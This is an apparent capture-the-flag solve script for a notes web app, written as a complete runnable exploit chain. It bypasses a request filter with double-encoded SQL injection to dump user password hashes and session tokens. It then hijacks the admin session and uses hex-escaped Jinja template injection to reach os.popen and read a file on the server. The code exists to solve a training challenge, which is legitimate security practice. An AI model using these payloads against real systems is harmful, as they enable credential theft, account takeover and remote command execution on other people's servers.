#!/usr/bin/env python3
import json
import re
import sys
import urllib.error
import urllib.parse
import urllib.request

DEFAULT_BASE = "http://127.0.0.1:8000"
DEFAULT_FLAG_PATH = "/flag"

FLAG_RE = re.compile(r"HackToday26\{[^}]+\}")


def http(url, data=None, headers=None, method=None):
    body = None
    if data is not None:
        body = data if isinstance(data, bytes) else data.encode()
    req = urllib.request.Request(url, data=body, method=method)
    for key, value in (headers or {}).items():
        req.add_header(key, value)

    try:
        with urllib.request.urlopen(req, timeout=15) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def double_encode(payload: str) -> str:
    once = "".join("%%%02X" % byte for byte in payload.encode())
    return once.replace("%", "%25")


def shell_quote(value: str) -> str:
    return "'" + value.replace("'", "'\\''") + "'"


def jinja_hex_literal(value: str) -> str:
    out = []
    for char in value:
        if char in "_.\\\"":
            out.append("\\x%02x" % ord(char))
        else:
            out.append(char)
    return '"' + "".join(out) + '"'


def step(number, title):
    print(f"\n\033[1;36m[{number}]\033[0m \033[1m{title}\033[0m")


def ok(message):
    print(f"    \033[32m+\033[0m {message}")


def warn(message):
    print(f"    \033[33m!\033[0m {message}")


def die(message):
    print(f"    \033[31mx\033[0m {message}")
    sys.exit(1)


def main():
    base = (sys.argv[1] if len(sys.argv) > 1 else DEFAULT_BASE).rstrip("/")
    flag_path = sys.argv[2] if len(sys.argv) > 2 else DEFAULT_FLAG_PATH
    search = f"{base}/api/notes/search"

    print(f"target: {base}")

    step(0, "Checking the target is alive")
    status, body = http(f"{search}?q=Semalam")
    if status != 200:
        die(f"expected 200 from the search API, got {status}: {body[:200]}")
    notes = json.loads(body)["results"]
    if not notes:
        die("search returned nothing; is the database seeded?")
    ok(f"search endpoint works ({len(notes)} hit(s) for 'Semalam')")

    step(1, "Confirming the request filter is in the way")
    status, body = http(f"{search}?q=" + urllib.parse.quote("' UNION SELECT 1-- -"))
    if status == 403:
        reason = json.loads(body).get("reason")
        ok(f"plain injection refused (403, reason={reason!r})")
    else:
        warn(f"expected 403, got {status} -- continuing anyway")

    step(2, "Double-encoding a UNION SELECT to dump the users table")
    payload = (
        "zzzz' UNION SELECT id,username,password_hash,session_token FROM users-- -"
    )
    encoded = double_encode(payload)
    ok(f"payload  : {payload}")
    ok(f"on the wire: {encoded[:60]}... ({len(encoded)} chars)")

    status, body = http(f"{search}?q={encoded}")
    if status != 200:
        die(f"injection failed with {status}: {body[:300]}")

    results = json.loads(body)["results"]
    users = {row["title"]: row for row in results if isinstance(row.get("title"), str)}
    if "admin" not in users:
        die(f"could not find the admin row in: {json.dumps(results)[:400]}")
    ok(f"leaked {len(users)} user row(s): {', '.join(sorted(users))}")

    admin = users["admin"]
    token = admin["author"]
    ok(f"admin password hash : {admin['body'][:32]}...")
    ok(f"admin session token : {token[:24]}...")

    step(3, "Replaying the admin session token")
    status, body = http(
        f"{base}/api/me", headers={"Cookie": f"session={token}"}
    )
    if status != 200:
        die(f"session replay failed with {status}: {body[:200]}")
    me = json.loads(body)
    if me.get("role") != "admin":
        die(f"expected the admin role, got: {me}")
    ok(f"logged in as {me['username']} with role={me['role']}")

    step(4, "Bypassing the template filter with \\x5f escapes")

    forbidden = "{{ 'a_b' }}"
    status, body = http(
        f"{base}/admin/render",
        data=json.dumps({"template": forbidden}),
        headers={
            "Content-Type": "application/json",
            "Cookie": f"session={token}",
        },
    )
    if status == 400:
        ok("confirmed: literal underscores are rejected")
    else:
        warn(f"filter behaved unexpectedly ({status}): {body[:160]}")

    command = f"cat {shell_quote(flag_path)}"
    ssti = (
        '{{lipsum|attr("\\x5f\\x5fglobals\\x5f\\x5f")'
        '|attr("\\x5f\\x5fgetitem\\x5f\\x5f")("os")'
        f'|attr("popen")({jinja_hex_literal(command)})|attr("read")()}}}}'
    )
    ok(f"template: {ssti}")

    status, body = http(
        f"{base}/admin/render",
        data=json.dumps({"template": ssti}),
        headers={
            "Content-Type": "application/json",
            "Cookie": f"session={token}",
        },
    )
    if status != 200:
        die(f"template render failed with {status}: {body[:300]}")

    rendered = json.loads(body).get("rendered", "")
    match = FLAG_RE.search(rendered)
    if not match:
        die(f"no flag in output: {rendered[:400]}")

    flag = match.group(0)
    print(f"\n\033[1;32m[+] FLAG: {flag}\033[0m\n")
    return flag


if __name__ == "__main__":
    main()
